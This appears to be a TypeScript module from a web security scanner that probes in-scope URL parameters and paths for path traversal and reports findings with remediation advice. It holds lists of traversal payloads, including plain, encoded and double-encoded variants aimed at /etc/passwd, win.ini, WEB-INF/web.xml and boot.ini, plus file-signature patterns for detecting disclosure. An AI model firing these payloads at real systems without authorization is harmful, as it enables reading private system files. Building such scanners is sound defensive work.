import type { ActiveFinding, ActiveProbe, ActiveProbeContext, ActiveResponse } from '../types.js';
import {
  createFinding,
  getParameterTargets,
  probeRequest,
  requestEvidence,
  responseEvidence,
  withQueryValue,
} from '../probe.js';

type DisclosedFile = 'Unix /etc/passwd' | 'Windows win.ini' | 'Java WEB-INF/web.xml' | 'Windows boot.ini';

interface TraversalPayload {
  name: string;
  value: string;
  rawEncoded?: boolean;
}

interface FileSignature {
  file: DisclosedFile;
  pattern: RegExp;
  requires?: RegExp;
}

const FILE_ISH_PARAMETER = /(?:file|filename|filepath|path|page|template|include|inc|doc|document|download|folder|root|dir|directory|resource|view|layout|lang|locale|content|read|load|module)/i;
const FILE_ISH_PATH = /(?:^|\/)(?:files?|downloads?|documents?|docs|static|assets|uploads?|images?|resources?|templates?|views?|includes?)(?:\/|$)|\.[a-zA-Z0-9]{1,8}$/i;

const PARAMETER_PAYLOADS: TraversalPayload[] = [
  { name: 'literal Unix parent segments', value: '../../../../../../../../etc/passwd' },
  { name: 'encoded slashes', value: '..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd', rawEncoded: true },
  { name: 'encoded dots and slashes', value: '%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd', rawEncoded: true },
  { name: 'double-encoded Unix traversal', value: '%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252fetc%252fpasswd', rawEncoded: true },
  { name: 'literal Windows backslashes', value: '..\\..\\..\\..\\..\\..\\windows\\win.ini' },
  { name: 'encoded Windows backslashes', value: '..%5c..%5c..%5c..%5c..%5c..%5cwindows%5cwin.ini', rawEncoded: true },
  { name: 'double-encoded Windows traversal', value: '..%255c..%255c..%255c..%255c..%255cboot.ini', rawEncoded: true },
  { name: 'Java web descriptor traversal', value: '../../../../../../WEB-INF/web.xml' },
  { name: 'encoded Java web descriptor traversal', value: '..%2f..%2f..%2f..%2fWEB-INF%2fweb.xml', rawEncoded: true },
  { name: 'Windows boot configuration traversal', value: '../../../../../../../../boot.ini' },
];

const AGGRESSIVE_PARAMETER_PAYLOADS: TraversalPayload[] = [
  { name: 'absolute Unix path', value: '/etc/passwd' },
  { name: 'Unix file URI', value: 'file:///etc/passwd' },
  { name: 'absolute Windows path', value: 'C:\\Windows\\win.ini' },
  { name: 'mixed separators', value: '..%2f..%5c..%2f..%5cwindows%5cwin.ini', rawEncoded: true },
];

const PATH_PAYLOADS: TraversalPayload[] = [
  { name: 'encoded path slashes', value: '..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd', rawEncoded: true },
  { name: 'encoded path dots and slashes', value: '%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd', rawEncoded: true },
  { name: 'double-encoded path traversal', value: '%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252fetc%252fpasswd', rawEncoded: true },
  { name: 'encoded Windows path traversal', value: '..%5c..%5c..%5c..%5c..%5cwindows%5cwin.ini', rawEncoded: true },
  { name: 'encoded Java descriptor path traversal', value: '..%2f..%2f..%2f..%2fWEB-INF%2fweb.xml', rawEncoded: true },
  { name: 'encoded boot configuration path traversal', value: '..%5c..%5c..%5c..%5c..%5cboot.ini', rawEncoded: true },
];

const FILE_SIGNATURES: FileSignature[] = [
  { file: 'Unix /etc/passwd', pattern: /(?:^|\n)root:x:0:0:[^\n]*/i },
  { file: 'Windows win.ini', pattern: /\[(?:extensions|fonts)\]/i },
  { file: 'Java WEB-INF/web.xml', pattern: /<(?:[\w-]+:)?web-app\b[^>]*>/i, requires: /<\/(?:[\w-]+:)?web-app\s*>/i },
  { file: 'Windows boot.ini', pattern: /\[boot loader\]/i, requires: /\[operating systems\]/i },
];

function hasSignature(body: string, signature: FileSignature): RegExpExecArray | null {
  const match = signature.pattern.exec(body);
  if (!match || match.index === undefined) return null;
  if (signature.requires && !signature.requires.test(body)) return null;
  return match;
}

function disclosedFile(response: ActiveResponse, baselineBody: string): { signature: FileSignature; match: RegExpExecArray } | null {
  if (response.status < 200 || response.status >= 300) return null;
  for (const signature of FILE_SIGNATURES) {
    const match = hasSignature(response.body, signature);
    if (!match) continue;
    if (hasSignature(baselineBody, signature) || baselineBody.includes(match[0])) continue;
    return { signature, match };
  }
  return null;
}

/**
 * withQueryValue performs normal component encoding. For explicitly encoded test cases,
 * replace a unique serialized value afterward so %2f and %252f reach the wire unchanged.
 */
function withRawQueryValue(rawUrl: string, parameter: string, rawValue: string): string {
  const placeholder = 'ssxTraversalValue9f31';
  const url = new URL(withQueryValue(rawUrl, parameter, placeholder));
  const serialized = new URLSearchParams([[parameter, placeholder]]).toString();
  const separator = serialized.indexOf('=');
  if (separator === -1) return withQueryValue(rawUrl, parameter, rawValue);
  const encodedName = serialized.slice(0, separator);
  const pairs = url.search.slice(1).split('&');
  const index = pairs.indexOf(serialized);
  if (index === -1) return withQueryValue(rawUrl, parameter, rawValue);
  pairs[index] = `${encodedName}=${rawValue}`;
  url.search = pairs.join('&');
  return url.toString();
}

function parameterRequestUrl(rawUrl: string, parameter: string, payload: TraversalPayload): string {
  return payload.rawEncoded
    ? withRawQueryValue(rawUrl, parameter, payload.value)
    : withQueryValue(rawUrl, parameter, payload.value);
}

function traversalFinding(
  targetUrl: string,
  requestUrl: string,
  response: ActiveResponse,
  file: DisclosedFile,
  signature: string,
  vector: string,
  discriminator: string,
): ActiveFinding {
  const index = response.body.indexOf(signature);
  return createFinding({
    probe: 'path-traversal',
    severity: 'high',
    confidence: 'high',
    title: `Path traversal discloses ${file} via ${vector}`,
    description: `A traversal payload in ${vector} returned the content signature of ${file}. User-controlled path segments can escape the intended file directory and read files accessible to the application process.`,
    url: targetUrl,
    method: 'GET',
    requestEvidence: requestEvidence('GET', requestUrl, `traversal_vector=${vector} followRedirects=false`),
    responseEvidence: responseEvidence(response, response.body.slice(Math.max(0, index - 80), Math.min(response.body.length, index + signature.length + 180))),
    remediation: 'Do not use request values as unrestricted filesystem paths. Map identifiers to allowed files, canonicalize and resolve the final path, verify that it remains beneath a fixed base directory, reject traversal separators and encoded variants, and run the application with minimal filesystem permissions.',
    cwe: 'CWE-22',
    owasp: 'A01:2021-Broken Access Control',
  }, discriminator);
}

function pathBases(context: ActiveProbeContext): string[] {
  const candidates = [
    { value: context.options.targetUrl, always: true },
    ...context.discovery.directories.map((value) => ({ value, always: true })),
    ...context.discovery.urls.map((value) => ({ value, always: false })),
  ];
  const bases = new Map<string, string>();
  for (const candidate of candidates) {
    try {
      const url = new URL(candidate.value);
      if (!context.client.scope.isInScope(url.toString())) continue;
      if (!candidate.always && !FILE_ISH_PATH.test(url.pathname)) continue;
      let pathname = url.pathname;
      if (/\.[a-zA-Z0-9]{1,8}$/.test(pathname)) pathname = pathname.slice(0, pathname.lastIndexOf('/') + 1);
      if (!pathname.endsWith('/')) pathname += '/';
      url.pathname = pathname;
      url.search = '';
      url.hash = '';
      const key = `${url.origin}${url.pathname}`;
      if (!bases.has(key)) bases.set(key, url.toString());
    } catch {
      continue;
    }
  }
  const limit = context.options.intensity === 'light' ? 2 : context.options.intensity === 'normal' ? 8 : 16;
  return [...bases.values()].sort().slice(0, limit);
}

export const pathTraversalProbe: ActiveProbe = {
  name: 'path-traversal',
  async run(context) {
    const findings: ActiveFinding[] = [];
    const parameterTargets = getParameterTargets(context)
      .filter((target) => FILE_ISH_PARAMETER.test(target.parameter));
    const parameterPayloads = context.options.intensity === 'aggressive'
      ? [...PARAMETER_PAYLOADS, ...AGGRESSIVE_PARAMETER_PAYLOADS]
      : PARAMETER_PAYLOADS;

    for (const target of parameterTargets) {
      const baseline = await probeRequest(context, target.url, { followRedirects: false });
      context.report('path-traversal');
      if (!baseline) continue;
      for (const payload of parameterPayloads) {
        const requestUrl = parameterRequestUrl(target.url, target.parameter, payload);
        const response = await probeRequest(context, requestUrl, { followRedirects: false });
        context.report('path-traversal');
        if (!response) continue;
        const disclosure = disclosedFile(response, baseline.body);
        if (!disclosure) continue;
        findings.push(traversalFinding(
          target.url,
          requestUrl,
          response,
          disclosure.signature.file,
          disclosure.match[0],
          `the "${target.parameter}" parameter (${payload.name})`,
          `parameter:${new URL(target.url).origin}${new URL(target.url).pathname}|${target.parameter}|${disclosure.signature.file}`,
        ));
        break;
      }
    }

    for (const base of pathBases(context)) {
      const baseline = context.discovery.responses.find((entry) => entry.url === base)
        ?? await probeRequest(context, base, { followRedirects: false });
      context.report('path-traversal');
      if (!baseline) continue;
      for (const payload of PATH_PAYLOADS) {
        const requestUrl = `${base}${payload.value}`;
        const response = await probeRequest(context, requestUrl, { followRedirects: false });
        context.report('path-traversal');
        if (!response) continue;
        const disclosure = disclosedFile(response, baseline.body);
        if (!disclosure) continue;
        const parsed = new URL(requestUrl);
        findings.push(traversalFinding(
          base,
          requestUrl,
          response,
          disclosure.signature.file,
          disclosure.match[0],
          `the request path (${payload.name})`,
          `path:${parsed.origin}${new URL(base).pathname}|${disclosure.signature.file}`,
        ));
        break;
      }
    }

    return findings.sort((left, right) => left.id.localeCompare(right.id));
  },
};
